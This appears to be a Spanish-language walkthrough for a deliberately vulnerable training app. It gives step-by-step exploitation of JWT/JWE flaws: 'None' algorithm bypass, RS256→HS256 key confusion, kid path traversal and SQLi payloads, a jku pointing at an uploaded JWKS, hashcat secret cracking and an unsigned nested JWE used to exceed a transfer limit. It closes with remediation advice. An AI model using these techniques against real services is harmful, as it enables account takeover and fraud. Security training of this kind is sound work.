# 🎟️ JWT / JWE: ataques avanzados

El token de sesión de Candela es un JWT RS256 (`kid: candela-main`). La función de verificación (`src/lib/jose.js`) tiene varias ramas vulnerables, como pasa en implementaciones hechas a mano o en librerías mal configuradas.

**Objetivo común:** llamar `GET /api/v1/admin/stats` con un token forjado de admin (`{"sub":1,"username":"admin","role":"admin"}`).

Herramientas: `tools/jwt/candela-jwt.js`, [jwt_tool](https://github.com/ticarpi/jwt_tool), extensión **JWT Editor** de Burp, `hashcat -m 16500`.

---

### <a id="jwt-none"></a>alg "none" con filtro case-sensitive ★★
<details><summary>🧭 Ruta de explotación</summary>

1. Decodifica tu token (`node tools/jwt/candela-jwt.js decode <jwt>`).
2. `alg: "none"` es rechazado: *Algoritmo "none" no permitido*.
3. La comparación es exacta, pero la rama de aceptación usa `toLowerCase()`. Prueba `None`, `NONE`, `nOnE`.
4. Token: `base64url({"alg":"None","typ":"JWT"}).base64url({"sub":1,"username":"admin","role":"admin"}).` (firma vacía, **conserva el punto final**).
   ```bash
   node tools/jwt/candela-jwt.js none
   ```
5. `GET /api/v1/admin/stats` con `Authorization: Bearer <token>`.

</details>

---

### <a id="jwt-key-confusion"></a>Key Confusion RS256 → HS256 ★★★★
<details><summary>🧭 Ruta de explotación</summary>

1. El servidor verifica con `verify(token, PUBLIC_KEY_PEM)` y toma el algoritmo **del header**. Si `alg=HS256`, usa la llave pública (un string público) como secreto HMAC.
2. Obtén la llave pública: `GET /.well-known/jwks.json` → JWK con `kid: candela-main`.
3. Convierte el JWK a PEM **SPKI** exacto (`-----BEGIN PUBLIC KEY-----`, líneas de 64 caracteres, **salto de línea final**). Cada byte cuenta.
   - Burp JWT Editor: *Keys → New RSA Key → pega el JWK → Copy Public Key as PEM*. Luego *New Symmetric Key* con `k = base64(PEM)`.
   - Node: `crypto.createPublicKey({key: jwk, format:'jwk'}).export({type:'spki', format:'pem'})`.
4. Firma HS256 con ese PEM como secreto:
   ```bash
   node tools/jwt/candela-jwt.js confusion http://localhost:3000
   ```
5. Si falla, prueba variantes del PEM: sin `\n` final, formato PKCS#1 (`BEGIN RSA PUBLIC KEY`). En auditorías reales prueba las tres.

</details>

---

### <a id="jwt-kid-traversal"></a>kid Path Traversal ★★★
<details><summary>🧭 Ruta de explotación</summary>

1. Pista en el código: los tokens de partners usan `kid` como **nombre de archivo** dentro de `/app/keys/` (ver `/.well-known/jwks.json` y el reto XXE: puedes leer `/app/keys/partner-2023.key`).
2. Con `kid: "../../../dev/null"` el servidor lee un archivo **vacío** → secreto HMAC = `""`.
   ```bash
   node tools/jwt/candela-jwt.js kid "" "../../../dev/null" ""
   ```
3. Alternativa: `kid: "partner-2023.key"` con el secreto `partner-legacy-hmac-2023\n` (leído vía XXE).
4. En otros entornos: `kid` con SQLi (`' UNION SELECT 'secret'--`) o inyección de comandos.

</details>

---

### <a id="jwt-jku"></a>jku apuntando a un JWKS subido a la propia app ★★★★
<details><summary>🧭 Ruta de explotación</summary>

1. El servidor acepta `jku` solo si empieza con `http://localhost:<puerto>/` (el mismo host).
2. La app permite subir **avatares** sin validar contenido y los sirve en `/uploads/<archivo>`.
3. Genera tu llave y tu JWKS:
   ```bash
   node tools/hybrid/candela-hybrid.js genkeys att
   node tools/jwt/candela-jwt.js jwks att.pub.pem attacker > jwks.json
   ```
4. Súbelo como avatar (**Mi perfil → Foto de perfil**) o con `POST /api/v1/users/me/avatar` `{"filename":"jwks.json","contentBase64":"..."}` → `{"url":"/uploads/3-...-jwks.json"}`.
5. Firma un token con `jku: http://localhost:3000/uploads/3-...-jwks.json` y `kid: attacker`:
   ```bash
   node tools/jwt/candela-jwt.js jku "" http://localhost:3000/uploads/<archivo> att.key.pem
   ```
6. Variantes reales: open redirect en el dominio permitido, `x5u`, `jwk` embebido en el header (CVE-2018-0114).

</details>

---

### <a id="jwt-weak-secret"></a>Secreto débil en tokens legacy ★★
<details><summary>🧭 Ruta de explotación</summary>

1. `POST /api/v0/login` con tus credenciales → token HS256 sin `kid`.
2. Crackea:
   ```bash
   echo -n '<token>' > jwt.txt
   hashcat -a 0 -m 16500 jwt.txt tools/wordlists/candela-secrets.txt
   # o: node tools/jwt/candela-jwt.js crack <token> tools/wordlists/candela-secrets.txt
   ```
   Secreto: `candela2019`.
3. Forja `{"sub":1,"username":"admin","role":"admin","legacy":true}` y llama `GET /api/v0/admin/export`.

</details>

---

### <a id="jwe-nested-unsigned"></a>JWE anidado sin verificar el JWS interno ★★★★
**Contexto:** las transferencias pre-aprobadas usan un *approval token* = JWE(RSA-OAEP-256, A256GCM) que contiene un JWS RS256 `{sub, to, maxAmount ≤ 1000, purpose}`.

<details><summary>🧭 Ruta de explotación</summary>

1. Solicita un token (**Transferencias → Con autorización** → *Solicitar autorización*). Es un JWE de 5 partes: no lo puedes leer, pero **sí puedes crear uno**: la llave `enc` es pública en `/.well-known/jwks.json`.
2. El servidor descifra y **solo verifica la firma interna si hay firma**. Crea un JWS interno con `alg: none` y `maxAmount: 1500`:
   ```bash
   node tools/jwt/candela-jwt.js nested-jwe http://localhost:3000 '{"sub":3,"to":"CA-1004","maxAmount":1500,"purpose":"transfer-approval"}'
   ```
3. Pega el resultado en el textarea y pulsa **Transferir con autorización** (o `POST /api/v1/transfers/approved`).
4. Ideas extra para JWE: `alg: dir` / `A128KW` con llaves débiles, *invalid curve* en ECDH-ES, `zip: DEF` (bomba de descompresión), confusión entre JWS y JWE en el mismo endpoint.

</details>

**Remediación general:** fijar el algoritmo esperado por llave (no leerlo del header), allowlist de `kid`, nunca resolver `jku`/`x5u` dinámicamente, secretos de 256 bits aleatorios, en JWE anidado verificar **siempre** el JWS interno y su emisor.
